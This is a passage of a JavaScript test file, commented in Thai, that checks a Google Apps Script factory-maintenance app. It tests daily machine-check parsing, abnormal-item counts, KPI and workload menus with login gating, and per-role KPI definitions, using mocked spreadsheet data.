  /* \u0e2b\u0e31\u0e27\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e0b\u0e49\u0e33\u0e01\u0e31\u0e19\u0e08\u0e23\u0e34\u0e07\u0e43\u0e19\u0e44\u0e1f\u0e25\u0e4c\u0e02\u0e2d\u0e07\u0e42\u0e23\u0e07\u0e07\u0e32\u0e19 (Cut-Slot \u0e0b\u0e49\u0e33 3 \u0e04\u0e39\u0e48) \u2014 \u0e15\u0e49\u0e2d\u0e07\u0e2d\u0e48\u0e32\u0e19\u0e14\u0e49\u0e27\u0e22 index */
  const CUT = [
    ["\u0e1b\u0e23\u0e30\u0e17\u0e31\u0e1a\u0e40\u0e27\u0e25\u0e32", "\u0e2b\u0e32\u0e01\u0e1e\u0e1a\u0e04\u0e27\u0e32\u0e21\u0e1c\u0e34\u0e14\u0e1b\u0e01\u0e15\u0e34\u0e43\u0e2b\u0e49\u0e40\u0e1e\u0e34\u0e48\u0e21\u0e23\u0e39\u0e1b", "\u0e27\u0e31\u0e19\u0e17\u0e35\u0e48\u0e1c\u0e25\u0e34\u0e15", "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23",
     "\u0e01\u0e30\u0e17\u0e33\u0e07\u0e32\u0e19 (Shift)",
     "\u0e15\u0e39\u0e49 Control [\u0e2a\u0e27\u0e34\u0e15\u0e0a\u0e4c\u0e2a\u0e30\u0e2d\u0e32\u0e14]",
     "\u0e15\u0e39\u0e49 Control [\u0e2a\u0e27\u0e34\u0e15\u0e0a\u0e4c\u0e2a\u0e30\u0e2d\u0e32\u0e14]",
     "\u0e21\u0e2d\u0e40\u0e15\u0e2d\u0e23\u0e4c [\u0e44\u0e21\u0e48\u0e2a\u0e31\u0e48\u0e19]",
     "Status Machine "],
    // \u0e23\u0e2d\u0e1a\u0e40\u0e0a\u0e49\u0e32: \u0e1c\u0e48\u0e32\u0e19\u0e2b\u0e21\u0e14 \u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e0b\u0e49\u0e33\u0e15\u0e31\u0e27\u0e17\u0e35\u0e48\u0e2a\u0e2d\u0e07\u0e27\u0e48\u0e32\u0e07 = \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e02\u0e2d\u0e07\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e19\u0e35\u0e49
    [T1, "", "2/10/0069", "Sloted machine #2", "\u0e01\u0e30\u0e40\u0e0a\u0e49\u0e32", "\u0e43\u0e0a\u0e48", "", "\u0e1b\u0e01\u0e15\u0e34", "\u0e1b\u0e01\u0e15\u0e34"],
    // \u0e23\u0e2d\u0e1a\u0e14\u0e36\u0e01: \u0e40\u0e08\u0e2d\u0e02\u0e49\u0e2d\u0e17\u0e35\u0e48\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19 2 \u0e02\u0e49\u0e2d \u0e04\u0e19\u0e25\u0e30\u0e23\u0e30\u0e1a\u0e1a\u0e04\u0e33\u0e15\u0e2d\u0e1a
    [T2, "http://pic", "2/10/0069", "Sloted machine #2", "\u0e01\u0e30\u0e14\u0e36\u0e01", "\u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48", "", "\u0e44\u0e21\u0e48\u0e1b\u0e01\u0e15\u0e34", "\u0e1b\u0e01\u0e15\u0e34"],
    [T0, "", "1/10/0069", "Sloted machine #2", "\u0e01\u0e30\u0e40\u0e0a\u0e49\u0e32", "\u0e43\u0e0a\u0e48", "", "\u0e1b\u0e01\u0e15\u0e34", "\u0e1b\u0e01\u0e15\u0e34"],
    [T0, "", "1/10/0069", "Slot \u0e44\u0e21\u0e48\u0e23\u0e39\u0e49\u0e08\u0e31\u0e01", "\u0e01\u0e30\u0e40\u0e0a\u0e49\u0e32", "\u0e43\u0e0a\u0e48", "", "\u0e1b\u0e01\u0e15\u0e34", "\u0e1b\u0e01\u0e15\u0e34"],
  ];
  const EXT = [
    ["\u0e1b\u0e23\u0e30\u0e17\u0e31\u0e1a\u0e40\u0e27\u0e25\u0e32", "\u0e27\u0e31\u0e19\u0e17\u0e35\u0e48\u0e1c\u0e25\u0e34\u0e15", "\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23",
     "\u0e0a\u0e38\u0e14\u0e09\u0e35\u0e14 [\u0e15\u0e39\u0e49\u0e04\u0e2d\u0e19\u0e42\u0e17\u0e23\u0e25\u0e1b\u0e01\u0e15\u0e34]",
     /* \u0e02\u0e49\u0e2d\u0e15\u0e23\u0e27\u0e08\u0e17\u0e35\u0e48\u0e0a\u0e37\u0e48\u0e2d\u0e21\u0e35\u0e04\u0e33\u0e27\u0e48\u0e32 "\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23" \u0e2d\u0e22\u0e39\u0e48\u0e02\u0e49\u0e32\u0e07\u0e43\u0e19 \u2014 UV \u0e02\u0e2d\u0e07\u0e08\u0e23\u0e34\u0e07\u0e21\u0e35\u0e41\u0e1a\u0e1a\u0e19\u0e35\u0e49\n        \u0e16\u0e49\u0e32\u0e2b\u0e32\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e42\u0e14\u0e22\u0e44\u0e21\u0e48\u0e01\u0e31\u0e19\u0e02\u0e49\u0e2d\u0e15\u0e23\u0e27\u0e08\u0e2d\u0e2d\u0e01 \u0e08\u0e30\u0e2d\u0e48\u0e32\u0e19\u0e42\u0e14\u0e19\u0e0a\u0e48\u0e2d\u0e07\u0e19\u0e35\u0e49\u0e41\u0e17\u0e19 */
     "\u0e44\u0e1f [\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23\u0e42\u0e0a\u0e27\u0e4c\u0e1b\u0e01\u0e15\u0e34]", "\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23"],
    [T1, "2/10/0069", "Extrusion machine #3 - 110", "\u0e43\u0e0a\u0e48",
     "\u0e44\u0e21\u0e48\u0e1b\u0e01\u0e15\u0e34", "\u0e2b\u0e22\u0e38\u0e14\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07"],
  ];

  const mk = (rows, name) => ({
    getLastRow: () => rows.length, getLastColumn: () => rows[0].length, getName: () => name,
    getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }),
    getRange: (r, c, nr, nc) => ({ getValues: () =>
      rows.slice(r - 1, r - 1 + (nr || 1))
          .map((x) => x.slice(c - 1, c - 1 + (nc || x.length))) }),
  });
  gas.SpreadsheetApp = { openById: () => ({ getName: () => "Daily Check Machine",
    getSheets: () => [mk(CUT, "Cut-Slot"), mk(EXT, "EXT")] }) };

  // \u2500\u2500 \u0e2b\u0e31\u0e27\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e41\u0e1a\u0e1a "\u0e01\u0e25\u0e38\u0e48\u0e21 [\u0e2b\u0e31\u0e27\u0e02\u0e49\u0e2d]" \u2500\u2500
  assert.strictEqual(J(gas.checkItemHead_("\u0e15\u0e39\u0e49 Control [\u0e2a\u0e27\u0e34\u0e15\u0e0a\u0e4c\u0e2a\u0e30\u0e2d\u0e32\u0e14]")),
    J({ group: "\u0e15\u0e39\u0e49 Control", label: "\u0e2a\u0e27\u0e34\u0e15\u0e0a\u0e4c\u0e2a\u0e30\u0e2d\u0e32\u0e14" }));
  assert.strictEqual(gas.checkItemHead_("\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e08\u0e31\u0e01\u0e23"), null,
    "\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e1b\u0e23\u0e30\u0e08\u0e33\u0e41\u0e16\u0e27\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e01\u0e25\u0e32\u0e22\u0e40\u0e1b\u0e47\u0e19\u0e02\u0e49\u0e2d\u0e15\u0e23\u0e27\u0e08");

  // \u2500\u2500 "\u0e44\u0e21\u0e48\u0e1b\u0e01\u0e15\u0e34" \u0e21\u0e35\u0e04\u0e33\u0e27\u0e48\u0e32 "\u0e1b\u0e01\u0e15\u0e34" \u0e2d\u0e22\u0e39\u0e48\u0e02\u0e49\u0e32\u0e07\u0e43\u0e19 \u2014 \u0e15\u0e49\u0e2d\u0e07\u0e40\u0e0a\u0e47\u0e04 "\u0e44\u0e21\u0e48" \u0e01\u0e48\u0e2d\u0e19 \u2500\u2500
  assert.strictEqual(gas.checkAnswer_("\u0e1b\u0e01\u0e15\u0e34"), "ok");
  assert.strictEqual(gas.checkAnswer_("\u0e44\u0e21\u0e48\u0e1b\u0e01\u0e15\u0e34"), "bad");
  assert.strictEqual(gas.checkAnswer_("\u0e43\u0e0a\u0e48"), "ok");
  assert.strictEqual(gas.checkAnswer_("\u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48"), "bad");
  assert.strictEqual(gas.checkAnswer_(""), "", "\u0e0a\u0e48\u0e2d\u0e07\u0e27\u0e48\u0e32\u0e07 = \u0e02\u0e49\u0e2d\u0e19\u0e35\u0e49\u0e44\u0e21\u0e48\u0e21\u0e35\u0e43\u0e19\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e02\u0e2d\u0e07\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e19\u0e35\u0e49");
  assert.strictEqual(gas.checkAnswer_("160"), "note", "\u0e15\u0e31\u0e27\u0e40\u0e25\u0e02\u0e40\u0e0a\u0e48\u0e19\u0e19\u0e49\u0e33\u0e2b\u0e19\u0e31\u0e01\u0e2a\u0e35 \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e1c\u0e48\u0e32\u0e19/\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19");

  // \u2500\u2500 \u0e2d\u0e48\u0e32\u0e19\u0e17\u0e38\u0e01\u0e0a\u0e35\u0e15 \u0e01\u0e23\u0e2d\u0e07\u0e14\u0e49\u0e27\u0e22\u0e27\u0e31\u0e19\u0e02\u0e2d\u0e07\u0e1b\u0e23\u0e30\u0e17\u0e31\u0e1a\u0e40\u0e27\u0e25\u0e32 \u2500\u2500
  const rows = gas.readCheckRange_("2026-10-02", "2026-10-02");
  assert.strictEqual(rows.length, 3, "2 \u0e23\u0e2d\u0e1a\u0e02\u0e2d\u0e07 Cut-Slot + 1 \u0e02\u0e2d\u0e07 EXT \u2014 \u0e41\u0e16\u0e27\u0e27\u0e31\u0e19\u0e01\u0e48\u0e2d\u0e19\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e15\u0e34\u0e14\u0e21\u0e32");
  assert.ok(rows.every((r) => !r["\u0e1c\u0e39\u0e49\u0e15\u0e23\u0e27\u0e08"]), "\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e16\u0e32\u0e21\u0e27\u0e48\u0e32\u0e43\u0e04\u0e23\u0e15\u0e23\u0e27\u0e08");

  const night = rows.filter((r) => r.__shift.indexOf("\u0e14\u0e36\u0e01") > -1)[0];
  assert.strictEqual(night.__bad, 2, "\u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48 + \u0e44\u0e21\u0e48\u0e1b\u0e01\u0e15\u0e34 = \u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19 2 \u0e02\u0e49\u0e2d");
  assert.strictEqual(night.__done, 2, "\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e0b\u0e49\u0e33\u0e17\u0e35\u0e48\u0e40\u0e27\u0e49\u0e19\u0e44\u0e27\u0e49\u0e15\u0e49\u0e2d\u0e07\u0e44\u0e21\u0e48\u0e16\u0e39\u0e01\u0e19\u0e31\u0e1a");
  assert.strictEqual(night["\u0e1c\u0e25\u0e01\u0e32\u0e23\u0e15\u0e23\u0e27\u0e08"], "\u0e1c\u0e34\u0e14\u0e1b\u0e01\u0e15\u0e34",
    "\u0e21\u0e35\u0e02\u0e49\u0e2d\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19 = \u0e1c\u0e34\u0e14\u0e1b\u0e01\u0e15\u0e34 \u0e41\u0e21\u0e49 Status Machine \u0e08\u0e30\u0e40\u0e02\u0e35\u0e22\u0e19\u0e27\u0e48\u0e32\u0e1b\u0e01\u0e15\u0e34");
  assert.strictEqual(night.__photo, "http://pic");

  // \u2500\u2500 \u0e2b\u0e19\u0e49\u0e32\u0e01\u0e23\u0e30\u0e14\u0e32\u0e19\u0e23\u0e32\u0e22\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07 \u2500\u2500
  const b = gas.apiGetDailyCheck("t", "2026-10-02");
  assert.strictEqual(b.total, 3);
  assert.strictEqual(b.checked, 2, "Sloted 2 \u0e01\u0e31\u0e1a Extrusion 110 \u0e15\u0e23\u0e27\u0e08\u0e41\u0e25\u0e49\u0e27 XPE 1 \u0e22\u0e31\u0e07");
  assert.strictEqual(b.abnormal, 2, "Sloted 2 \u0e01\u0e31\u0e1a Extrusion 110 \u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19\u0e17\u0e31\u0e49\u0e07\u0e04\u0e39\u0e48");
  const ex = gas.apiCheckDetail("t", "Extrusion machine #3 - 110", "2026-10-02");
  assert.strictEqual(ex.status, "\u0e2b\u0e22\u0e38\u0e14\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07",
    "\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e15\u0e49\u0e2d\u0e07\u0e21\u0e32\u0e08\u0e32\u0e01\u0e0a\u0e48\u0e2d\u0e07\u0e2a\u0e16\u0e32\u0e19\u0e30\u0e08\u0e23\u0e34\u0e07 \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e02\u0e49\u0e2d\u0e15\u0e23\u0e27\u0e08\u0e17\u0e35\u0e48\u0e0a\u0e37\u0e48\u0e2d\u0e04\u0e25\u0e49\u0e32\u0e22\u0e01\u0e31\u0e19");
  assert.strictEqual(ex.badCount, 1);
  assert.strictEqual(b.noWho, true, "\u0e15\u0e49\u0e2d\u0e07\u0e1a\u0e2d\u0e01\u0e2b\u0e19\u0e49\u0e32\u0e40\u0e27\u0e47\u0e1a\u0e27\u0e48\u0e32\u0e1f\u0e2d\u0e23\u0e4c\u0e21\u0e22\u0e31\u0e07\u0e44\u0e21\u0e48\u0e21\u0e35\u0e04\u0e2d\u0e25\u0e31\u0e21\u0e19\u0e4c\u0e1c\u0e39\u0e49\u0e15\u0e23\u0e27\u0e08");
  /* วันที่ยังไม่มีใครตรวจเลย ห้ามขึ้นเตือน "ฟอร์มไม่ถามชื่อผู้ตรวจ" — ไม่มีแถวให้ดู ไม่ใช่ฟอร์มขาดช่อง
     (เคยขึ้นทั้งที่ฟอร์มมีช่องผู้ตรวจแล้ว เพราะ every() ของลิสต์ว่างเป็นจริงเสมอ) */
  const quiet = gas.apiGetDailyCheck("t", "2030-01-01");
  assert.strictEqual(quiet.checked, 0);
  assert.strictEqual(quiet.noWho, false, "ยังไม่มีใครตรวจ = ยังไม่รู้ ต้องไม่เตือน");
  const sl = b.machines.filter((x) => x.name === "Sloted 2")[0];
  assert.strictEqual(sl.abnormal, true, "\u0e23\u0e2d\u0e1a\u0e25\u0e48\u0e32\u0e2a\u0e38\u0e14\u0e02\u0e2d\u0e07\u0e27\u0e31\u0e19\u0e04\u0e37\u0e2d\u0e01\u0e30\u0e14\u0e36\u0e01 \u0e0b\u0e36\u0e48\u0e07\u0e44\u0e21\u0e48\u0e1c\u0e48\u0e32\u0e19");
  assert.strictEqual(sl.badCount, 2);
  assert.strictEqual(b.machines.filter((x) => x.name === "XPE 1")[0].checked, false);

  // \u2500\u2500 \u0e23\u0e32\u0e22\u0e25\u0e30\u0e40\u0e2d\u0e35\u0e22\u0e14\u0e23\u0e32\u0e22\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07 \u2500\u2500
  const d = gas.apiCheckDetail("t", "Sloted machine #2", "2026-10-02");
  assert.strictEqual(d.found, true);
  assert.strictEqual(d.machine, "Sloted 2", "\u0e0a\u0e37\u0e48\u0e2d\u0e40\u0e04\u0e23\u0e37\u0e48\u0e2d\u0e07\u0e15\u0e49\u0e2d\u0e07\u0e1c\u0e48\u0e32\u0e19\u0e15\u0e32\u0e23\u0e32\u0e07\u0e0a\u0e37\u0e48\u0e2d\u0e40\u0e14\u0e34\u0e21");
  assert.strictEqual(d.rounds, 2, "\u0e27\u0e31\u0e19\u0e40\u0e14\u0e35\u0e22\u0e27\u0e15\u0e23\u0e27\u0e08\u0e2a\u0e2d\u0e07\u0e23\u0e2d\u0e1a \u0e15\u0e49\u0e2d\u0e07\u0e1a\u0e2d\u0e01\u0e44\u0e27\u0e49");
  assert.strictEqual(d.badCount, 2, "\u0e40\u0e2d\u0e32\u0e23\u0e2d\u0e1a\u0e25\u0e48\u0e32\u0e2a\u0e38\u0e14 \u0e44\u0e21\u0e48\u0e43\u0e0a\u0e48\u0e23\u0e2d\u0e1a\u0e41\u0e23\u0e01");
  assert.strictEqual(J(d.groups.map((g) => g.group)), J(["\u0e15\u0e39\u0e49 Control", "\u0e21\u0e2d\u0e40\u0e15\u0e2d\u0e23\u0e4c"]),
    "\u0e08\u0e31\u0e14\u0e01\u0e25\u0e38\u0e48\u0e21\u0e15\u0e32\u0e21\u0e2b\u0e31\u0e27\u0e02\u0e49\u0e2d\u0e43\u0e19\u0e1f\u0e2d\u0e23\u0e4c\u0e21");
  assert.strictEqual(d.bad.length, 2);

  // \u0e27\u0e31\u0e19\u0e17\u0e35\u0e48\u0e44\u0e21\u0e48\u0e21\u0e35\u0e01\u0e32\u0e23\u0e15\u0e23\u0e27\u0e08
  assert.strictEqual(gas.apiCheckDetail("t", "XPE 1", "2026-10-02").found, false);
  /* ══ sourceAudit: ตัวตรวจที่รันเองหลังตั้ง Script Property ══
     ต้องบอกสองเรื่องที่หน้าจอบอกไม่ได้ — ชื่อเครื่องที่ผูกทะเบียนไม่ติด
     กับชีตที่ไม่มีคอลัมน์ผู้ตรวจ ทั้งคู่เป็นอาการเงียบที่ไม่มี error ให้จับ */
  const au = gas.sourceAudit();
  assert.ok(au.indexOf("✗ Slot ไม่รู้จัก") > -1,
    "ชื่อที่ไม่มีในทะเบียนต้องถูกรายงาน");
  assert.ok(au.indexOf("✗ Sloted machine #2") === -1,
    "ชื่อที่ผูกทะเบียนติดแล้วไม่ต้องขึ้นให้รก");
  assert.ok(au.indexOf("ผู้ตรวจ: ✗") > -1,
    "ชีตที่ไม่มีคอลัมน์ผู้ตรวจต้องรายงาน");
}

/* ═══ เมนู KPI แยกออกมาเป็นหน้าของตัวเอง ═══ */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  const idx = fs.readFileSync("gas/index.html", "utf8");

  assert.ok(idx.includes('data-tab="kpi"'), "ต้องมีปุ่มเมนู KPI");
  assert.ok(app.includes('kpi:    ["KPI"'), "ต้องมีชื่อหน้าของเมนู KPI");
  assert.ok(/NEED_LOGIN = \[[^\]]*"kpi"/.test(app), "หน้า KPI ต้องบังคับล็อกอิน");

  /* แถบแท็บย่อยของ Dashboard ต้องไม่มี KPI ซ้ำ — มันมีเมนูของตัวเองแล้ว
     แต่พาเนล #sub-kpi ต้องคงอยู่ เพราะเมนู KPI ใช้พาเนลเดียวกันนี้ */
  const subs = app.match(/const SUB_TABS = \[([\s\S]*?)\n\];/);
  assert.ok(subs, "หา SUB_TABS ไม่เจอ");
  assert.ok(!/\["kpi"/.test(subs[1]), "Dashboard Summary ต้องไม่มีแท็บย่อย KPI ซ้ำกับเมนู KPI");
  assert.ok(idx.includes('id="sub-kpi"'), "พาเนล #sub-kpi ต้องยังอยู่ — เมนู KPI ใช้มัน");
  assert.ok(/if \(!solo && SOLO_SUB\[subTab\]\) subTab = "overview"/.test(app),
    "กลับมา Dashboard ต้องรีเซ็ตแท็บย่อย ไม่งั้นค้างที่พาเนลของเมนูอื่นโดยไม่มีปุ่มไหน active");

  /* ═══ ภาระงานช่าง — เมนูของตัวเอง เฉพาะหัวหน้างานขึ้นไป ═══
     ใช้ท่าเดียวกับ KPI เป๊ะ ๆ ทั้งคู่ยืม #tab-report มาโชว์แท็บย่อยเดียว
     ถ้าวันหนึ่งมีเมนูที่สามมาใช้ท่านี้ ต้องเพิ่มใน SOLO_SUB ที่เดียว */
  assert.ok(idx.includes('data-tab="workload"'), "ต้องมีปุ่มเมนูภาระงานช่าง");
  assert.ok(app.includes('workload: ["ภาระงานช่าง"'), "ต้องมีชื่อหน้าของเมนูภาระงานช่าง");
  assert.ok(/NEED_LOGIN = \[[^\]]*"workload"/.test(app), "หน้าภาระงานช่างต้องบังคับล็อกอิน");
  assert.ok(!/\["workload"/.test(subs[1]),
    "Dashboard Summary ต้องไม่มีแท็บย่อยภาระงานช่างซ้ำกับเมนูใหม่");
  assert.ok(idx.includes('id="sub-workload"'), "พาเนล #sub-workload ต้องยังอยู่ — เมนูใหม่ใช้มัน");

  const solo = app.match(/const SOLO_SUB = \{([^}]*)\}/);
  assert.ok(solo, "หา SOLO_SUB ไม่เจอ");
  assert.ok(/kpi:\s*"kpi"/.test(solo[1]) && /workload:\s*"workload"/.test(solo[1]),
    "ทั้ง KPI และภาระงานช่างต้องอยู่ใน SOLO_SUB");
  assert.ok(/panelOf = \(name\) => \(SOLO_SUB\[name\] \? "report" : name\)/.test(app),
    "ทั้งสองเมนูต้องชี้กลับไปที่ #tab-report ไม่ใช่ก๊อป DOM ออกมาเป็นอีกหน้า");

  /* หัวหน้าเท่านั้น — ซ่อนปุ่มไม่ใช่การกันสิทธิ์ แต่ชั้นจริงคือ #tab-report
     ที่ applyLock ซ่อนทั้งก้อนเมื่อไม่ใช่ lead และ showTab ที่ return ก่อนวาด */
  assert.ok(/\$\("#navWorkload"\)\?\.classList\.toggle\("hidden", !lead\)/.test(app),
    "เมนูภาระงานช่างต้องขึ้นเฉพาะหัวหน้างานขึ้นไป");
  assert.ok(/if \(panelOf\(name\) === "report"\) \{\s*\n\s*if \(!canViewAll\(\)\) return;/.test(app) && /const canViewAll = \(\) => isLead\(\) \|\| isTV\(\) \|\| ISO\.restricted;/.test(app),
    "showTab ต้องกันซ้ำอีกชั้น ไม่ใช่เชื่อว่าปุ่มถูกซ่อนไปแล้ว");

  /* ทุกคีย์ในรายการ "ดูทีละตัว" ต้องเป็นคีย์ที่ kpiDrill รู้จักจริง
     ไม่งั้นเลือกแล้วหน้าเงียบ ไม่มีอะไรขึ้น และไม่มี error ให้เห็นด้วย */
  const known = ["onTime", "mttr", "doneRate", "ftf", "cost", "open", "breakdown",
                 "repeat", "repeatMachine", "repeatCause"];
  KPI_PICK.forEach(([key, label]) => {
    assert.ok(known.includes(key), `KPI_PICK มีคีย์ที่ kpiDrill ไม่รู้จัก: ${key}`);
    assert.ok(label && label.length, `${key}: ต้องมีชื่อให้คนอ่าน`);
  });
  assert.strictEqual(new Set(KPI_PICK.map(([k]) => k)).size, KPI_PICK.length, "คีย์ซ้ำ");

  // ใช้ตัวสร้างตารางร่วมกัน ไม่ลอกโค้ดไว้สองที่
  assert.ok(app.includes("const drillHead = (d)") && app.includes("const drillBody = (d)"));
  assert.strictEqual((app.match(/drillBody\(d\)/g) || []).length, 2,
    "ตารางรายละเอียดต้องวาดด้วยตัวสร้างเดียวกันทั้งในโมดอลและในหน้า");
}

/* ═══ Phase 4: การ์ดผลงานของฉัน ═══ */
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(app.includes("paintMyScore(user);"), "หน้าต้อนรับต้องเรียกการ์ดผลงานของฉัน");
  assert.ok(fs.readFileSync("gas/index.html", "utf8").includes('id="wcMine"'), "ต้องมีที่วางการ์ด");
  /* ห้ามเอาคะแนนรวมหรือชื่อคนอื่นมาขึ้นตรงนี้ — หน้าต้อนรับเป็นที่ให้กำลังใจตัวเอง
     ไม่ใช่กระดานจัดอันดับ ซึ่งทำให้ช่างเลี่ยงงานยากและแย่งงานง่าย */
  const fn = app.slice(app.indexOf("function paintMyScore"), app.indexOf("function showWelcome"));
  assert.ok(!fn.includes(".total"), "การ์ดผลงานของฉันต้องไม่โชว์คะแนนรวม");
  assert.ok(fn.includes("prevDate"), "ต้องเทียบกับเดือนที่แล้วของตัวเอง");
}

/* ═══ KPI แยกตามตำแหน่ง ═══
   สี่ตำแหน่งทำงานคนละอย่าง วัดด้วยไม้บรรทัดอันเดียวกันไม่ได้ —
   เอา MTTR ไปวัดช่างเทคนิคคุมเครื่อง เขาก็ได้ศูนย์ทุกเดือนทั้งที่ทำงานเต็มที่ */
{
  const roles = Object.keys(ROLE_KPI);
  assert.strictEqual(roles.length, 4, "ต้องมีครบสี่ตำแหน่ง");

  roles.forEach((key) => {
    const d = ROLE_KPI[key];
    assert.ok(d.label && d.note, `${key}: ต้องมีชื่อและคำอธิบายว่าตำแหน่งนี้ถูกวัดเรื่องอะไร`);
    assert.ok(["ticket", "check", "lead", "dept"].includes(d.source), `${key}: แหล่งข้อมูลไม่รู้จัก`);
    // ทุกคอลัมน์ที่ตำแหน่งนั้นเรียกใช้ ต้องมีนิยามจริง ไม่งั้นตารางพังตอนเลือกตำแหน่งนั้น
    d.cols.forEach((c) => assert.ok(TS_COL[c], `${key}: ไม่มีนิยามคอลัมน์ ${c}`));
    // น้ำหนักต้องชี้ไปที่ตัวชี้วัดที่ตำแหน่งนั้นมีจริง ไม่ใช่ให้คะแนนจากของที่ไม่ได้วัด
    Object.keys(d.weights).forEach((w) =>
      assert.ok(d.cols.includes(w + "Rate"), `${key}: ให้น้ำหนัก ${w} ทั้งที่ไม่ได้วัดตัวนั้น`));
  });

  /* ตำแหน่งที่ยังวัดไม่ครบต้องประกาศไว้ว่าขาดอะไร ไม่ใช่เงียบ
     หน้าจอที่เงียบทำให้คนเข้าใจว่าระบบวัดครบแล้ว ซึ่งอันตรายกว่าการบอกว่ายังวัดไม่ได้ */
  ["CONTROL", "TECHLEAD", "MAINTLEAD"].forEach((key) => {
    assert.ok(ROLE_KPI[key].missing.length, `${key}: ต้องบอกว่าตัวไหนยังวัดให้ไม่ได้`);
    ROLE_KPI[key].missing.forEach(([what, why]) => {
      assert.ok(what && why, `${key}: ต้องบอกทั้ง "ขาดอะไร" และ "เพราะอะไร"`);
    });
  });

  // ช่างซ่อมบำรุงเป็นตำแหน่งเดียวที่ข้อมูลครบ จึงเป็นตำแหน่งเดียวที่ให้คะแนนรวมได้
  assert.strictEqual(ROLE_KPI.MAINT.missing.length, 0);
  assert.ok(Object.keys(ROLE_KPI.MAINT.weights).length, "ช่างซ่อมบำรุงต้องมีน้ำหนักคะแนน");
  /* ช่างเทคนิคให้คะแนนได้แล้วตั้งแต่มีสถานีประจำ — ตัวหารคือ "เครื่องของสถานีเขา"
     แต่คะแนนต้องมาจากความครอบคลุมอย่างเดียว ยังไม่เอาจำนวนครั้งมาคิด เพราะยังไม่มีตารางเวร */
  assert.strictEqual(J(Object.keys(ROLE_KPI.CONTROL.weights)), J(["cover"]),
    "ช่างเทคนิควัดที่ตรวจครบทุกเครื่องของสถานี ไม่ใช่ตรวจเยอะ");
  assert.ok(ROLE_KPI.CONTROL.cols.includes("shouldMachines"),
    "ต้องโชว์ตัวหารให้เห็น ไม่ใช่โชว์แต่เปอร์เซ็นต์");
  assert.ok(ROLE_KPI.CONTROL.missing.some(([w]) => w.includes("รอบ")),
    "ยังวัดไม่ได้ว่าตรวจครบทุกรอบไหม — ต้องบอกไว้");

  // นิยามคอลัมน์ต้องครบรูปแบบ [label, get, kind, isBad, drillKey]
  Object.entries(TS_COL).forEach(([key, def]) => {
    assert.strictEqual(def.length, 5, `TS_COL.${key}: รูปแบบไม่ครบ`);
    assert.ok(["pct", "num", "wk", "txt"].includes(def[2]), `TS_COL.${key}: หน่วยไม่รู้จัก`);
    assert.strictEqual(typeof def[1], "function");
    assert.strictEqual(typeof def[3], "function");
  });

  // คีย์ drill ที่คอลัมน์อ้างถึง ต้องเป็นคีย์ที่ techDrill รู้จักจริง
  const known = ["closed", "ftf", "onTime", "log", "repeat", "pm", "open", ""];
  Object.entries(TS_COL).forEach(([key, def]) => {
    assert.ok(known.includes(def[4]) || def[4] === "raised" || def[4] === "verify",
      `TS_COL.${key}: ชี้ไป drill ที่ไม่มี (${def[4]})`);
  });
}

/* ชื่อเมนูต้องเปลี่ยนครบทุกไฟล์ ไม่ใช่เปลี่ยนแค่ที่เห็นบนจอ */
{
  // ตรวจเฉพาะไฟล์โค้ด — README อ้างชื่อเดิมได้ เพราะต้องเล่าว่าเปลี่ยนมาจากอะไร
  ["gas/app.html", "gas/index.html"].forEach((f) => {
    assert.ok(!fs.readFileSync(f, "utf8").includes("Dashboard KPI"),
      `${f}: ยังเหลือชื่อเดิม "Dashboard KPI"`);
  });
}

/* ═══ ไฟล์พารามิเตอร์จริงของโรงงาน — ทรง wide หลายชีต ไม่มีชีต "Machines" ═══
   ของจริงชื่อ "EXT Condition data" มีชีต Data / Data UV / Data Cut-Slot / Std.parameter / Chart
   เดิมหน้านี้ตายทั้งหน้าเพราะหาชีต Machines ไม่เจอ ทั้งที่ตั้ง PARAM_SHEET_ID ถูกแล้ว */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
